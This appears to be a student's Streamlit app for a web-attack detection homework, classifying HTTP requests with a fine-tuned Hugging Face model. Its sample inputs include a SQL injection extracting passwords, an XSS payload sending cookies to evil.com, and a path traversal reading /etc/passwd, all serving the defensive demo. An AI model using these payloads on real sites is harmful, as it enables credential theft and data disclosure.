#!/usr/bin/env python3
"""
Streamlit Web Application for ISOM5160 Homework 3: Web-Attack Detection.

Loads a fine-tuned text classification model from the Hugging Face Hub and
classifies HTTP requests, URL paths, query strings, or server log entries as
Benign Traffic or Web Attack (Malicious Payload) with percentage confidence.
"""

from typing import Any, Dict, Optional, Tuple

import streamlit as st
from transformers import pipeline

# Module-level constants
PATCH_VERSION = "Patch v1.0"
STUDENT_ID = "21216793"
HF_MODEL_REPO = "YOUR_HF_USERNAME/isom5160-web-attack-detector"  # Replace with your HF Hub repo ID
MAX_INPUT_CHARS = 1024
MAX_TOKEN_LENGTH = 256
DISCLAIMER_TEXT = (
    "Teaching Prototype Notice: This application is an ISOM5160 course prototype, "
    "not a production security control."
)

LABEL_DISPLAY_MAP: Dict[str, str] = {
    "LABEL_0": "Benign Traffic",
    "BENIGN": "Benign Traffic",
    "0": "Benign Traffic",
    "LABEL_1": "Web Attack (Malicious Payload)",
    "PAYLOAD": "Web Attack (Malicious Payload)",
    "1": "Web Attack (Malicious Payload)",
}

ATTACK_LABELS = {"LABEL_1", "PAYLOAD", "1"}

SAMPLE_INPUTS: Dict[str, str] = {
    "Select an example...": "",
    "Benign: Standard Product Search": "GET /api/v1/products?category=electronics&sort=price_asc HTTP/1.1",
    "Attack: SQL Injection (UNION SELECT)": "GET /login.php?user=admin' UNION SELECT username, password FROM users-- HTTP/1.1",
    "Attack: Cross-Site Scripting (XSS)": "POST /comment?text=<script>fetch('http://evil.com/steal?c='+document.cookie)</script>",
    "Attack: Path Traversal": "GET /download.php?file=../../../../etc/passwd HTTP/1.1",
}


def prepare_input(raw_text: str) -> Tuple[str, bool]:
    """
    Normalise user input by stripping whitespace and capping excessive length.

    Parameters:
        raw_text (str): Raw request or log-like text entered by the user.

    Returns:
        Tuple[str, bool]: Cleaned text (at most MAX_INPUT_CHARS) and truncation flag.
    """
    cleaned = (raw_text or "").strip()
    if len(cleaned) > MAX_INPUT_CHARS:
        return cleaned[:MAX_INPUT_CHARS], True
    return cleaned, False


def get_hf_token() -> Optional[str]:
    """
    Retrieve an optional Hugging Face access token from Streamlit Cloud secrets.

    Parameters:
        None

    Returns:
        Optional[str]: Token string if configured in st.secrets, otherwise None.
    """
    try:
        token = st.secrets.get("HF_TOKEN")
        return str(token) if token else None
    except Exception:
        return None


@st.cache_resource
def load_model() -> Any:
    """
    Load the fine-tuned web-attack detection pipeline from the Hugging Face Hub.

    Parameters:
        None

    Returns:
        Any: Initialised Hugging Face text-classification pipeline on CPU.
    """
    if HF_MODEL_REPO.startswith("YOUR_HF_USERNAME/"):
        raise ValueError(
            "HF_MODEL_REPO is still set to the placeholder value. "
            "Update HF_MODEL_REPO in app.py with your Hugging Face Hub repository ID."
        )

    hf_token = get_hf_token()
    return pipeline(
        "text-classification",
        model=HF_MODEL_REPO,
        device="cpu",
        model_kwargs={"low_cpu_mem_usage": False},
        token=hf_token,
    )


def model_score(text: str, classifier: Any) -> Tuple[str, float, bool]:
    """
    Classify request or log-like text and return a human-readable label and percentage.

    Parameters:
        text (str): Sanitized HTTP request, URL path, query string, or log entry.
        classifier (Any): Loaded Hugging Face text-classification pipeline.

    Returns:
        Tuple[str, float, bool]: (display_label, confidence_percent, is_attack).
    """
    outputs = classifier(text, truncation=True, max_length=MAX_TOKEN_LENGTH)
    top_result = outputs[0]
    raw_label = str(top_result.get("label", "")).strip().upper()
    confidence_pct = float(top_result.get("score", 0.0)) * 100.0
    display_label = LABEL_DISPLAY_MAP.get(raw_label, raw_label)
    is_attack = raw_label in ATTACK_LABELS
    return display_label, confidence_pct, is_attack


def main() -> None:
    """
    Render the Streamlit Web-Attack Detection UI and handle user classification requests.

    Parameters:
        None

    Returns:
        None
    """
    print(f"ISOM5160 Homework 3 -- Web-Attack Detector ({PATCH_VERSION}) | Student ID: {STUDENT_ID}")

    st.set_page_config(page_title="Web-Attack Detector — ISOM5160 HW3", layout="centered")
    st.title("Web-Attack Detector")
    st.caption(f"Student ID: {STUDENT_ID}  |  {PATCH_VERSION}  |  Model: `{HF_MODEL_REPO}`")
    st.info(DISCLAIMER_TEXT)

    pick = st.selectbox("Sample Request / Log Entry", list(SAMPLE_INPUTS.keys()))
    default_text = SAMPLE_INPUTS.get(pick, "")
    raw_input = st.text_area(
        "HTTP Request, Query String, URL Path, or Log Entry",
        value=default_text,
        height=120,
        placeholder="Paste an HTTP request line, query string, URL path, or log entry...",
    )

    if st.button("Analyze", type="primary"):
        cleaned_text, was_truncated = prepare_input(raw_input)
        if not cleaned_text:
            st.warning("Please enter or select a request or log entry before analyzing.")
            return

        if was_truncated:
            st.info(
                f"Input exceeded {MAX_INPUT_CHARS} characters and was safely truncated "
                f"to {MAX_INPUT_CHARS} characters for analysis."
            )

        try:
            with st.spinner("Loading fine-tuned model and analyzing request..."):
                classifier = load_model()
                display_label, confidence_pct, is_attack = model_score(cleaned_text, classifier)
        except Exception as exc:
            st.error(f"Unable to load or run the classification model: {exc}")
            return

        st.subheader("Classification Result")
        if is_attack:
            st.error(f"**Prediction:** {display_label}  |  **Confidence:** {confidence_pct:.2f}%")
            st.write(
                "**Recommended Action:** Flag for security review or challenge with secondary "
                "verification before allowing the request."
            )
        else:
            st.success(f"**Prediction:** {display_label}  |  **Confidence:** {confidence_pct:.2f}%")
            st.write(
                "**Recommended Action:** Request appears normal; allow traffic under standard monitoring."
            )


if __name__ == "__main__":
    main()
